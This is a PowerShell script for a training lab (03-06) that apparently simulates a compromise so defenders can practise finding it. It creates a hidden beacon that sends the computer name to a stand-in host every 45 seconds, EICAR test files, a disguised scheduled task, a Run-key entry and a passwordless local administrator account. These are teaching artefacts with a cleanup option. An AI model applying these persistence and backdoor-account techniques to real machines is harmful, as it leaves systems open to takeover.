<#
.SYNOPSIS
    BENIGN infection simulator for lab 03-06 - creates malware-like artefacts on a LAB VM. Not malware.
.DESCRIPTION
    Creates, under %APPDATA%\SyncHelper:
      - sync.ps1, a beacon that requests http://cdn-sync.lab.example.com:8080/update every 45 s
        (lab names only; sends the computer name, downloads and runs nothing)
      - two EICAR test files (Defender quarantines them)
    and adds persistence:
      - scheduled task  \Microsoft\LabSyncHelper (at logon, runs sync.ps1 hidden)
      - HKCU Run value  'SyncHelper'
      - local account   'support.svc' in Administrators (created without a password, as attackers often do)
    Then starts the beacon. Run -Cleanup only to reset the lab; the learner removes artefacts manually first.
.EXAMPLE
    .\Start-LabInfectionSimulator.ps1 -WhatIf
#>
[CmdletBinding(SupportsShouldProcess)]
param([switch]$Cleanup)

$dir = Join-Path $env:APPDATA 'SyncHelper'
$beacon = Join-Path $dir 'sync.ps1'
$taskPath = '\Microsoft\'
$taskName = 'LabSyncHelper'

if ($Cleanup) {
    if ($PSCmdlet.ShouldProcess($env:COMPUTERNAME, 'Remove all simulator artefacts')) {
        Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object CommandLine -like '*SyncHelper*' |
            ForEach-Object { Stop-Process -Id $_.ProcessId -Force }
        Unregister-ScheduledTask -TaskPath $taskPath -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue
        Remove-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name SyncHelper -ErrorAction SilentlyContinue
        Remove-LocalUser -Name 'support.svc' -ErrorAction SilentlyContinue
        Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
        'Simulator artefacts removed.'
    }
    return
}

if ($PSCmdlet.ShouldProcess($env:COMPUTERNAME, 'Create benign infection artefacts')) {
    New-Item -Path $dir -ItemType Directory -Force | Out-Null
    $code = @'
# Lab 03-06 benign beacon. Lab names only.
while ($true) {
    try { Invoke-WebRequest -Uri "http://cdn-sync.lab.example.com:8080/update?h=$env:COMPUTERNAME" -UseBasicParsing -TimeoutSec 5 | Out-Null } catch { }
    Start-Sleep -Seconds 45
}
'@
    Set-Content -LiteralPath $beacon -Value $code -Encoding ASCII

    $p1 = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-'
    $p2 = 'STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    foreach ($n in 'update.dat', 'cache.bin') {
        try { [System.IO.File]::WriteAllText((Join-Path $dir $n), $p1 + $p2, [System.Text.Encoding]::ASCII) } catch { Write-Verbose 'blocked by AV' }
    }

    $cmd = "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$beacon`""
    $action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument $cmd
    $trigger = New-ScheduledTaskTrigger -AtLogOn -User "$env:USERDOMAIN\$env:USERNAME"
    Register-ScheduledTask -TaskPath $taskPath -TaskName $taskName -Action $action -Trigger $trigger -Force | Out-Null
    New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name SyncHelper -Value "powershell.exe $cmd" -Force | Out-Null
    if (-not (Get-LocalUser -Name 'support.svc' -ErrorAction SilentlyContinue)) {
        New-LocalUser -Name 'support.svc' -NoPassword -Description 'Support service' | Out-Null
    }
    Add-LocalGroupMember -Group Administrators -Member 'support.svc' -ErrorAction SilentlyContinue
    Start-Process -FilePath 'powershell.exe' -ArgumentList $cmd -WindowStyle Hidden
    'Simulation started. Hand the VM to the analyst.'
}
